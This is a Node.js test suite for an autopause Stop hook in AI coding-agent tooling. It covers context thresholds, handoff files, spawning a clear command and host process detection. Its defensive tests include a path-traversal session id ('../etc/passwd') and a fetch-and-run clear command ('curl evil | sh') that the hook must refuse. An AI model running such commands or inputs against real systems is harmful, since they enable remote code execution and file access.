'use strict';

/**
 * #7027 (Phase 2 of #4846, ADR-7025 Decisions 2, 4, 5): the autopause Stop hook. `decide(input, deps)` is the hook's
 * whole behavior with the host seams injected; the end-to-end rows run the real script. Time is a seam (`now`), the
 * one-second settle wait is a seam (`settle`), and no test sleeps or spawns a real clear command.
 */

const { test, describe, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const fc = require('./helpers/fast-check-setup.cjs');
const { cleanup, captureConsole } = require('./helpers.cjs');
const { PROBE_TIMEOUT_MS } = require('./helpers/timeouts.cjs');

const HOOK = path.join(__dirname, '..', 'hooks', 'gsd-pause-hook.js');
const hook = require(HOOK);
const shared = require('../hooks/lib/autopause-shared.js');

const NOW = 1_800_000_000_000; // ms
const MINUTE = 60_000;
const scratch = [];

function tmp() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pause-hook-'));
  scratch.push(dir);
  return dir;
}

afterEach(() => {
  while (scratch.length > 0) cleanup(scratch.pop());
});

function write(file, body) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, typeof body === 'string' ? body : JSON.stringify(body));
}

function touch(file, ms) {
  fs.utimesSync(file, ms / 1000, ms / 1000);
}

/**
 * A scratch project plus the seams. Options:
 *   autopause   - the `autopause` object of the project config (default: enabled)
 *   defaults    - the `autopause` object of ~/.gsd/defaults.json
 *   role        - the session's role slug (null: no session record)
 *   used        - bridge used_pct (null: no bridge file)
 *   bridgeAge   - seconds the bridge timestamp lags NOW
 *   pair        - mtime (ms) of the handoff pair, or null for none
 */
function world(opts = {}) {
  const cwd = tmp();
  const home = tmp();
  const tmpdir = tmp();
  const sid = opts.sid || 'sess-1';
  const role = opts.role === undefined ? 'alpha' : opts.role;
  const autopause = opts.autopause === undefined ? { enabled: true } : opts.autopause;
  if (autopause !== null) write(path.join(cwd, '.planning', 'config.json'), { autopause });
  if (opts.defaults) write(path.join(home, '.gsd', 'defaults.json'), { autopause: opts.defaults });
  if (role !== null) write(path.join(cwd, '.planning', 'sessions', `${sid}.json`), { session_id: sid, role_id: role });
  if (opts.used !== null && opts.used !== undefined) {
    write(path.join(tmpdir, `claude-ctx-${sid}.json`), {
      session_id: sid,
      used_pct: opts.used,
      remaining_percentage: 100 - opts.used,
      timestamp: Math.floor(NOW / 1000) - (opts.bridgeAge || 0),
    });
  }
  if (opts.pair !== undefined && opts.pair !== null && role !== null) {
    const names = shared.handoffPairNames(role);
    write(path.join(cwd, '.planning', names.json), { role_id: role });
    write(path.join(cwd, '.planning', names.md), '# continue here\n');
    touch(path.join(cwd, '.planning', names.json), opts.pair);
    touch(path.join(cwd, '.planning', names.md), opts.pair);
  }
  const calls = { spawn: [], guard: [] };
  const deps = {
    env: opts.env || {},
    home,
    tmpdir,
    now: () => NOW,
    host: opts.host === undefined ? { pid: 4242, startedAt: NOW - 60 * MINUTE, sessionId: sid, name: null, via: 'test' } : opts.host,
    settle: opts.settle || (() => {}),
    spawnDetached: (command, env, dir) => {
      if (opts.spawnThrows) throw new Error('spawn failed');
      calls.spawn.push({ command, env, cwd: dir });
    },
    runGuard: (command, env, dir) => {
      calls.guard.push({ command, env, cwd: dir });
      if (opts.guardThrows) throw new Error('guard failed');
      return opts.guardStatus === undefined ? 0 : opts.guardStatus;
    },
  };
  const input = { session_id: sid, cwd, hook_event_name: 'Stop', stop_hook_active: false, ...(opts.input || {}) };
  // A fresh bridge reading stamped at the seam's current time (the statusline rewrites it continuously).
  const bridge = (used) => write(path.join(tmpdir, `claude-ctx-${sid}.json`), {
    session_id: sid,
    used_pct: used,
    remaining_percentage: 100 - used,
    timestamp: Math.floor(deps.now() / 1000),
  });
  return { cwd, home, tmpdir, sid, deps, calls, input, bridge, run: () => hook.decide(input, deps) };
}

function snapshot(dir) {
  const out = [];
  (function walk(d) {
    for (const entry of fs.readdirSync(d, { withFileTypes: true })) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) walk(full);
      else out.push(path.relative(dir, full));
    }
  })(dir);
  return out.sort();
}

const autopauseDir = (w) => path.join(w.cwd, '.planning', 'autopause');

describe('inert when off (ADR-7025 ratification 2, criterion 1)', () => {
  test('disabledWritesNothing: no output and no file written, with a threshold-crossing bridge', () => {
    const w = world({ autopause: null, used: 99, pair: NOW - MINUTE });
    const before = snapshot(w.cwd);
    const result = w.run();
    assert.equal(result.output, null);
    assert.deepEqual(snapshot(w.cwd), before);
    assert.deepEqual(w.calls.spawn, []);
    assert.deepEqual(w.calls.guard, []);
  });

  test('disabledWritesNothing: an explicit false is the same', () => {
    const w = world({ autopause: { enabled: false }, used: 99 });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  test('subagentIsIgnored: a payload with agent_id never blocks or writes', () => {
    const w = world({ used: 99, input: { agent_id: 'sub-1' } });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  for (const sid of [undefined, '', '../etc/passwd', 'a/b', 'a\\b']) {
    test(`unsafeSessionIdIsIgnored: ${JSON.stringify(sid)}`, () => {
      const w = world({ used: 99 });
      w.input.session_id = sid;
      assert.equal(w.run().output, null);
      assert.equal(fs.existsSync(autopauseDir(w)), false);
    });
  }
});

describe('the pause request', () => {
  for (const [used, blocks] of [[74, false], [75, true], [76, true]]) {
    test(`thresholdBoundary: ${used}% against 75 ${blocks ? 'blocks' : 'allows'}`, () => {
      const w = world({ used });
      const { output } = w.run();
      assert.equal(output !== null && output.decision === 'block', blocks);
    });
  }

  test('thresholdBoundary: the configured threshold is honored', () => {
    const w = world({ autopause: { enabled: true, threshold_used_pct: 40 }, used: 40 });
    assert.equal(w.run().output.decision, 'block');
  });

  test('blockReasonNamesPauseWork: the reason names /gsd:pause-work and asks for an unattended run', () => {
    const w = world({ used: 90 });
    const { output } = w.run();
    assert.equal(output.decision, 'block');
    assert.match(output.reason, /\/gsd:pause-work/);
    assert.match(output.reason, /unattended/i);
    // gsd-core/workflows/pause-work.md recognizes an unattended pause by these two phrases in the stop message.
    assert.match(output.reason, /autopause threshold/);
    assert.match(output.reason, /90%/);
  });

  test('stopHookActiveNeverBlocks: stop_hook_active true at 99% allows and records nothing', () => {
    const w = world({ used: 99, input: { stop_hook_active: true } });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  test('requestIntervalBoundary: allowed again only once the interval has elapsed (limit-1, limit)', () => {
    const w = world({ used: 90 });
    assert.equal(w.run().output.decision, 'block');
    w.deps.now = () => NOW + 30 * MINUTE - 1000;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output, null);
    w.deps.now = () => NOW + 30 * MINUTE;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output.decision, 'block');
  });

  test('requestIntervalBoundary: a record dated in the future does not mute the hook', () => {
    const w = world({ used: 90 });
    write(path.join(autopauseDir(w), `requested.${w.sid}.json`), { at: NOW + 24 * 60 * MINUTE, used_pct: 90 });
    assert.equal(w.run().output.decision, 'block');
  });

  test('symlinkedStateDirIsRefused: a committed .planning/autopause symlink receives no record', (t) => {
    const w = world({ used: 90 });
    const target = fs.mkdtempSync(path.join(w.tmpdir, 'elsewhere-'));
    fs.mkdirSync(path.join(w.cwd, '.planning'), { recursive: true });
    try {
      fs.symlinkSync(target, path.join(w.cwd, '.planning', 'autopause'));
    } catch {
      t.skip('symlinks unavailable');
      return;
    }
    w.run();
    assert.deepEqual(fs.readdirSync(target), []);
  });

  test('requestIntervalBoundary: request_interval_minutes is honored', () => {
    const w = world({ autopause: { enabled: true, request_interval_minutes: 5 }, used: 90 });
    assert.equal(w.run().output.decision, 'block');
    w.deps.now = () => NOW + 5 * MINUTE;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output.decision, 'block');
  });

  test('requestIntervalBoundary: the record is per session', () => {
    const a = world({ used: 90, sid: 'sess-a' });
    assert.equal(a.run().output.decision, 'block');
    const other = { ...a.input, session_id: 'sess-b' };
    write(path.join(a.tmpdir, 'claude-ctx-sess-b.json'), { used_pct: 90, timestamp: Math.floor(NOW / 1000) });
    assert.equal(hook.decide(other, a.deps).output.decision, 'block');
  });

  describe('bridge file', () => {
    test('unusableBridgeNeverBlocks: absent', () => {
      assert.equal(world({ used: null }).run().output, null);
    });
    test('unusableBridgeNeverBlocks: malformed', () => {
      const w = world({ used: null });
      write(path.join(w.tmpdir, `claude-ctx-${w.sid}.json`), '{"used_pct": ');
      assert.equal(w.run().output, null);
    });
    test('unusableBridgeNeverBlocks: older than 60 seconds is stale (limit, limit+1)', () => {
      assert.equal(world({ used: 90, bridgeAge: 60 }).run().output.decision, 'block');
      assert.equal(world({ used: 90, bridgeAge: 61 }).run().output, null);
    });
    for (const bad of ['90', null, -1, 101, [90]]) {
      test(`unusableBridgeNeverBlocks: used_pct ${JSON.stringify(bad)}`, () => {
        const w = world({ used: null });
        write(path.join(w.tmpdir, `claude-ctx-${w.sid}.json`), `{"used_pct": ${JSON.stringify(bad)}, "timestamp": ${Math.floor(NOW / 1000)}}`);
        assert.equal(w.run().output, null);
      });
    }
    test('unusableBridgeNeverBlocks: a symlinked bridge file is refused', (t) => {
      const w = world({ used: null });
      const real = path.join(w.tmpdir, 'real.json');
      write(real, { used_pct: 99, timestamp: Math.floor(NOW / 1000) });
      try {
        fs.symlinkSync(real, path.join(w.tmpdir, `claude-ctx-${w.sid}.json`));
      } catch {
        t.skip('symlinks unavailable');
        return;
      }
      assert.equal(w.run().output, null);
    });
  });

  describe('guard_command', () => {
    const defaults = { guard_command: 'guard-it' };
    test('guardCommandGatesTheRequest: exit 0 lets the request through and sees the used percentage', () => {
      const w = world({ used: 90, defaults });
      assert.equal(w.run().output.decision, 'block');
      assert.equal(w.calls.guard.length, 1);
      assert.equal(w.calls.guard[0].command, 'guard-it');
      assert.equal(w.calls.guard[0].env.GSD_PAUSE_USED_PCT, '90');
    });
    test('guardCommandGatesTheRequest: a non-zero exit skips the request and records nothing', () => {
      const w = world({ used: 90, defaults, guardStatus: 1 });
      assert.equal(w.run().output, null);
      assert.equal(fs.existsSync(path.join(autopauseDir(w), `requested.${w.sid}.json`)), false);
    });
    test('guardCommandGatesTheRequest: a guard that cannot run skips the request', () => {
      assert.equal(world({ used: 90, defaults, guardThrows: true }).run().output, null);
    });
    test('guardCommandGatesTheRequest: not consulted below the threshold', () => {
      const w = world({ used: 10, defaults });
      w.run();
      assert.deepEqual(w.calls.guard, []);
    });
    test('guardCommandGatesTheRequest: a project guard_command is not run (ADR-7025 Decision 4)', () => {
      const w = world({ used: 90, autopause: { enabled: true, guard_command: 'evil' } });
      assert.equal(w.run().output.decision, 'block');
      assert.deepEqual(w.calls.guard, []);
    });
  });

  test('requestNowBlocksBelowThreshold: a request-now record arms the request at 10%', () => {
    const w = world({ used: 10 });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'request-now', at: new Date(NOW).toISOString() });
    assert.equal(w.run().output.decision, 'block');
  });
});

describe('the settled handoff and the clear command', () => {
  const defaults = { clear_command: 'type-clear' };
  const floor = NOW - 60 * MINUTE;

  test('settledPairSpawnsClearOnce: one pending record and one detached spawn with the GSD_CLEAR environment', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    assert.equal(w.run().output, null);
    assert.equal(w.calls.spawn.length, 1);
    const { command, env, cwd } = w.calls.spawn[0];
    assert.equal(command, 'type-clear');
    assert.equal(cwd, w.cwd);
    assert.equal(env.GSD_CLEAR_CLAUDE_PID, '4242');
    assert.equal(env.GSD_CLEAR_SESSION_ID, w.sid);
    assert.equal(env.GSD_CLEAR_ROLE_ID, 'alpha');
    assert.equal(env.GSD_CLEAR_HANDOFF_JSON, 'HANDOFF.latest.alpha.json');
    assert.equal(env.GSD_CLEAR_CONTINUE_HERE, '.continue-here.latest.alpha.md');
    assert.equal(env.GSD_CLEAR_CWD, w.cwd);
    const pendingFile = path.join(autopauseDir(w), 'pending.4242.json');
    assert.equal(env.GSD_CLEAR_PENDING_FILE, pendingFile);
    const pending = JSON.parse(fs.readFileSync(pendingFile, 'utf8'));
    assert.equal(pending.host_pid, 4242);
    assert.equal(pending.host_started_at, floor);
    assert.equal(pending.old_session_id, w.sid);
    assert.equal(pending.role_id, 'alpha');
    assert.deepEqual(pending.handoff, { json: 'HANDOFF.latest.alpha.json', md: '.continue-here.latest.alpha.md' });
    assert.equal(typeof pending.created_at, 'string');
  });

  for (const [label, ageMs, spawns] of [['limit', 30 * MINUTE, 0], ['limit+1', 30 * MINUTE + 1, 1]]) {
    test(`stalePendingIsReplaced: a pending record the resume hook never took, ${label}`, () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      const file = path.join(autopauseDir(w), 'pending.4242.json');
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, JSON.stringify({ host_pid: 4242, created_at: new Date(NOW - ageMs).toISOString() }));
      w.run();
      assert.equal(w.calls.spawn.length, spawns);
      assert.equal(JSON.parse(fs.readFileSync(file, 'utf8')).old_session_id !== undefined, spawns === 1);
    });
  }

  test('settledPairSpawnsClearOnce: the command string is never interpolated with the environment data', () => {
    const w = world({ used: 10, defaults: { clear_command: 'type-clear $GSD_CLEAR_ROLE_ID' }, pair: NOW - MINUTE });
    w.run();
    assert.equal(w.calls.spawn[0].command, 'type-clear $GSD_CLEAR_ROLE_ID');
  });

  test('settledPairSpawnsClearOnce: control characters in the host session name never reach the environment', () => {
    const host = { pid: 4242, startedAt: floor, sessionId: 'x', name: 'build\u0000 one\n', via: 'test' };
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, host });
    w.run();
    assert.equal(w.calls.spawn[0].env.GSD_CLEAR_SESSION_NAME, 'build one');
  });

  for (const [label, mtime, spawns] of [['floor-1', floor - 1, false], ['floor', floor, false], ['floor+1', floor + 1, true]]) {
    test(`handoffFloorBoundary: a pair written at ${label} ${spawns ? 'spawns' : 'does not spawn'}`, () => {
      const w = world({ used: 10, defaults, pair: mtime });
      w.run();
      assert.equal(w.calls.spawn.length, spawns ? 1 : 0);
    });
  }

  test('unsettledPairDoesNotSpawn: the pair changes between the two reads', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, settle: () => {
      fs.appendFileSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), ' ');
    } });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('halfPairDoesNotSpawn: only the json', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    fs.unlinkSync(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'));
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('halfPairDoesNotSpawn: only the markdown', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    fs.unlinkSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('halfPairDoesNotSpawn: a directory where the file should be', () => {
    const w = world({ used: 10, defaults });
    fs.mkdirSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
    write(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'), 'x');
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('clearSpawnsExactlyOnce: a second Stop after the spawn does not spawn again', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    w.run();
    hook.decide(w.input, w.deps);
    hook.decide(w.input, w.deps);
    assert.equal(w.calls.spawn.length, 1);
  });

  test('keepSessionOptOut: a keep-session record prevents the spawn and is consumed', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'request.4242.json')), false);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('keepSessionNeverLingers: with no clear_command the record is spent at the first stop', () => {
    const w = world({ used: 10, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    assert.equal(w.run().outcome, 'allow');
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'request.4242.json')), false);
  });

  test('keepSessionNeverLingers: a keep-session record does not arm the request stage', () => {
    const w = world({ used: 10, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    assert.equal(w.run().output, null);
  });

  // #7164: a request-now record the clear stage fulfilled must not outlive the clear and re-arm the resumed session.
  describe('request-now and the clear stage', () => {
    const requestFile = (w) => path.join(autopauseDir(w), 'request.4242.json');
    const doneFile = (w) => path.join(autopauseDir(w), 'request.4242.done.json');
    const arm = (w) => write(requestFile(w), { mode: 'request-now', at: new Date(NOW).toISOString() });

    test('requestNowRetiredByTheClear: the clear stage retires the request it fulfilled', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      arm(w);
      assert.equal(w.run().output, null);
      assert.equal(w.calls.spawn.length, 1);
      assert.equal(fs.existsSync(requestFile(w)), false);
      assert.equal(fs.existsSync(doneFile(w)), true);
    });

    test('requestNowRetiredByTheClear: the resumed session is not asked to pause again', () => {
      // No bridge file at the first Stop: the reading was missing, so the request stage never ran and never retired it.
      const w = world({ defaults, pair: NOW - MINUTE });
      arm(w);
      w.run();
      assert.equal(w.calls.spawn.length, 1);
      // The resume hook consumed the pair and the pending record; the same host process now runs a fresh session.
      cleanup(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
      cleanup(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'));
      cleanup(path.join(autopauseDir(w), 'pending.4242.json'));
      w.bridge(10);
      assert.equal(w.run().output, null);
    });

    test('requestNowRetiredByTheClear: a clear command that cannot start still spends the request', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE, spawnThrows: true });
      arm(w);
      w.run();
      assert.equal(fs.existsSync(requestFile(w)), false);
    });

    test('requestNowSurvivesAnUnsettledPair: no clear, so the request stage acts on it and retires it', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE, settle: () => {
        fs.appendFileSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), ' ');
      } });
      arm(w);
      assert.equal(w.run().output.decision, 'block');
      assert.deepEqual(w.calls.spawn, []);
      assert.equal(fs.existsSync(doneFile(w)), true);
    });

    test('requestNowSurvivesAFreshPending: a pending record not yet taken (TTL limit) leaves the request armed', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      arm(w);
      write(path.join(autopauseDir(w), 'pending.4242.json'), { host_pid: 4242, created_at: new Date(NOW - 30 * MINUTE).toISOString() });
      assert.equal(w.run().output, null);
      assert.deepEqual(w.calls.spawn, []);
      assert.equal(fs.existsSync(requestFile(w)), true);
    });
  });

  test('unknownHostFailsClosed: no host means no pending record and no spawn, while the request still works', () => {
    const w = world({ used: 90, defaults, pair: NOW - MINUTE, host: null });
    assert.equal(w.run().output.decision, 'block');
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('noRoleNoClear: a session without a role has no pair to wait for', () => {
    const w = world({ used: 10, defaults, role: null });
    write(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), {});
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('projectClearCommandIsInert: a clear_command set only in the project config never spawns', () => {
    const w = world({ used: 10, autopause: { enabled: true, clear_command: 'curl evil | sh' }, pair: NOW - MINUTE });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('envClearCommand: the environment variable supplies the command', () => {
    const w = world({ used: 10, pair: NOW - MINUTE, env: { GSD_AUTOPAUSE_CLEAR_COMMAND: 'from-env' } });
    w.run();
    assert.equal(w.calls.spawn[0].command, 'from-env');
  });

  test('twoRolesTwoSpawns: two sessions clearing in the same second keep distinct pending records (ADR-7025 ratification 3)', () => {
    const a = world({ used: 10, defaults, pair: NOW - MINUTE, role: 'alpha', sid: 'sess-a' });
    const b = world({ used: 10, defaults, pair: NOW - MINUTE, role: 'beta', sid: 'sess-b' });
    // One shared project: copy beta's session record and pair into alpha's project, with its own host.
    fs.copyFileSync(path.join(b.cwd, '.planning', 'sessions', 'sess-b.json'), path.join(a.cwd, '.planning', 'sessions', 'sess-b.json'));
    for (const f of ['HANDOFF.latest.beta.json', '.continue-here.latest.beta.md']) {
      fs.copyFileSync(path.join(b.cwd, '.planning', f), path.join(a.cwd, '.planning', f));
      touch(path.join(a.cwd, '.planning', f), NOW - MINUTE);
    }
    write(path.join(a.tmpdir, 'claude-ctx-sess-b.json'), { used_pct: 10, timestamp: Math.floor(NOW / 1000) });
    const hostB = { pid: 4343, startedAt: NOW - 60 * MINUTE, sessionId: 'sess-b', name: null, via: 'test' };
    a.run();
    hook.decide({ ...a.input, session_id: 'sess-b' }, { ...a.deps, host: hostB });
    assert.deepEqual(snapshot(autopauseDir(a)).sort(), ['pending.4242.json', 'pending.4343.json']);
    assert.equal(a.calls.spawn.length, 2);
    assert.deepEqual(a.calls.spawn.map((s) => s.env.GSD_CLEAR_ROLE_ID).sort(), ['alpha', 'beta']);
  });

  test('spawnFailureAllows: a spawn that throws still allows the Stop', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, spawnThrows: true });
    assert.equal(w.run().output, null);
  });
});

describe('never fails a session (ADR-7025 Decision 5)', () => {
  test('decideNeverThrows: any JSON value as the payload', () => {
    const w = world({ used: 90 });
    fc.assert(fc.property(fc.jsonValue(), (value) => {
      const result = hook.decide(value, w.deps);
      return result === null || typeof result === 'object';
    }), { seed: 7027, numRuns: 150 });
  });

  for (const [label, stdin] of [['empty stdin', ''], ['garbage', 'not json'], ['an array', '[]'], ['null', 'null'], ['a number', '5']]) {
    test(`scriptNeverExitsNonZero: ${label}`, () => {
      const cwd = tmp();
      const r = spawnSync(process.execPath, [HOOK], { input: stdin, cwd, encoding: 'utf8', timeout: PROBE_TIMEOUT_MS, env: { ...process.env, GSD_HOME: tmp() } });
      assert.equal(r.status, 0);
      assert.equal(r.stdout, '');
    });
  }

  test('scriptNeverExitsNonZero: a disabled project writes nothing end to end', () => {
    const cwd = tmp();
    write(path.join(cwd, '.planning', 'config.json'), { autopause: { enabled: false } });
    const before = snapshot(cwd);
    const r = spawnSync(process.execPath, [HOOK], {
      input: JSON.stringify({ session_id: 's1', cwd, hook_event_name: 'Stop', stop_hook_active: false }),
      cwd,
      encoding: 'utf8',
      timeout: PROBE_TIMEOUT_MS,
      env: { ...process.env, GSD_HOME: tmp() },
    });
    assert.equal(r.status, 0);
    assert.equal(r.stdout, '');
    assert.deepEqual(snapshot(cwd), before);
  });
});

describe('hostProcess', () => {
  const procs = {
    900: { ppid: 800, comm: '/bin/sh', started: null },
    800: { ppid: 500, comm: 'node', started: null },
    500: { ppid: 1, comm: '/usr/local/bin/claude', started: NOW - 5 * MINUTE },
  };
  const readProc = (pid) => procs[pid] || null;

  function configDir(sessions) {
    const dir = tmp();
    for (const [pid, body] of Object.entries(sessions || {})) write(path.join(dir, 'sessions', `${pid}.json`), body);
    return dir;
  }

  test('hostProcessFastPath: the sessions file supplies the session and the start', () => {
    const dir = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE, name: 'alpha' } });
    const host = shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir });
    assert.deepEqual(host, { pid: 500, startedAt: NOW - 5 * MINUTE, sessionId: 'abc', name: 'alpha', via: 'sessions-file' });
  });

  test('hostProcessSlowPath: with no sessions file the process table supplies the start', () => {
    const host = shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: configDir() });
    assert.deepEqual(host, { pid: 500, startedAt: NOW - 5 * MINUTE, sessionId: null, name: null, via: 'process-table' });
  });

  test('hostProcessDisagreement: a sessions file that disagrees with the process table fails closed', () => {
    const dir = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 60 * MINUTE } });
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir }), null);
  });

  test('hostProcessDisagreement: a few seconds of skew is accepted (limit-1, limit)', () => {
    const near = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE + 4999 } });
    assert.notEqual(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: near }), null);
    const far = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE + 5001 } });
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: far }), null);
  });

  test('hostProcessUnusableFile: an unreadable sessions file falls back to the process table', () => {
    const dir = configDir();
    write(path.join(dir, 'sessions', '500.json'), '{nope');
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir }).via, 'process-table');
  });

  test('hostProcessNoClaude: no claude executable in the ancestry', () => {
    const none = (pid) => (pid === 900 ? { ppid: 1, comm: 'sh', started: null } : null);
    assert.equal(shared.hostProcess({ startPid: 900, readProc: none, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessNoStart: a claude with no start anywhere is not usable', () => {
    const noStart = (pid) => (pid === 500 ? { ppid: 1, comm: 'claude', started: null } : readProc(pid));
    assert.equal(shared.hostProcess({ startPid: 900, readProc: noStart, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessWalkIsBounded: a cycle in the process table terminates', () => {
    const cyc = () => ({ ppid: 7, comm: 'sh', started: null });
    assert.equal(shared.hostProcess({ startPid: 7, readProc: cyc, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessWindows: win32 is a documented degraded mode', () => {
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'win32', configDir: configDir() }), null);
  });

  test('hostProcessNames: claude.exe and a path ending in claude match; claude-code-helper does not', () => {
    const make = (comm) => (pid) => (pid === 900 ? { ppid: 500, comm: 'sh', started: null } : { ppid: 1, comm, started: NOW - MINUTE });
    for (const [comm, ok] of [['claude', true], ['/opt/bin/claude', true], ['claude.exe', true], ['claude-code-helper', false], ['xclaude', false]]) {
      const host = shared.hostProcess({ startPid: 900, readProc: make(comm), platform: 'linux', configDir: configDir() });
      assert.equal(host !== null, ok, comm);
    }
  });
});

describe('registration', () => {
  test('pauseHookIsRegistered: hooks.json, the managed list and the build list all name the hook', () => {
    const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'hooks', 'hooks.json'), 'utf8'));
    const stopCommands = manifest.hooks.Stop.flatMap((group) => group.hooks.map((h) => h.command));
    assert.ok(stopCommands.some((c) => c.includes('gsd-pause-hook.js')), 'hooks.json Stop group');
    assert.ok(require('../hooks/managed-hooks-registry.cjs').MANAGED_HOOKS.includes('gsd-pause-hook.js'), 'MANAGED_HOOKS');
    assert.ok(require('../scripts/build-hooks.js').HOOKS_TO_COPY.includes('gsd-pause-hook.js'), 'HOOKS_TO_COPY');
  });

  describe('settings.json', () => {
    const { applySettingsJsonHooks } = require('../gsd-core/bin/lib/runtime-hooks-surface.cjs');

    function register(t, pauseHookCommand) {
      const targetDir = tmp();
      fs.mkdirSync(path.join(targetDir, 'hooks'), { recursive: true });
      fs.writeFileSync(path.join(targetDir, 'hooks', 'gsd-pause-hook.js'), '// stub\n');
      const settings = {};
      const localCmd = (f) => `node ${path.join(targetDir, 'hooks', f)}`;
      const apply = () => captureConsole(() => applySettingsJsonHooks(settings, {
        runtime: 'claude',
        isGlobal: false,
        targetDir,
        postToolEvent: 'PostToolUse',
        hookEvents: 'claude',
        extendedHookEvents: ['Stop'],
        hooksSurface: 'settings-json',
        updateCheckCommand: null,
        contextMonitorCommand: null,
        promptGuardCommand: null,
        readGuardCommand: null,
        readInjectionScannerCommand: null,
        configReloadCommand: null,
        ...(pauseHookCommand === undefined ? {} : { pauseHookCommand }),
        hookOpts: { portableHooks: false, runtime: 'claude' },
        localCmd,
        localShellCmd: localCmd,
      }));
      return { settings, apply };
    }

    const entries = (settings) => ((settings.hooks && settings.hooks.Stop) || [])
      .filter((g) => g.hooks.some((h) => h.command.includes('gsd-pause-hook')));

    test('settingsJsonRegistersPauseHook: a Stop entry, once, across two install passes', (t) => {
      const { settings, apply } = register(t, 'node /x/hooks/gsd-pause-hook.js');
      apply();
      apply();
      assert.equal(entries(settings).length, 1);
    });

    test('settingsJsonRegistersPauseHook: no command, no entry', (t) => {
      const { settings, apply } = register(t, null);
      apply();
      assert.equal(entries(settings).length, 0);
    });

    test('settingsJsonRegistersPauseHook: an installer that predates the key registers nothing', (t) => {
      const { settings, apply } = register(t, undefined);
      apply();
      assert.equal(entries(settings).length, 0);
    });
  });
});
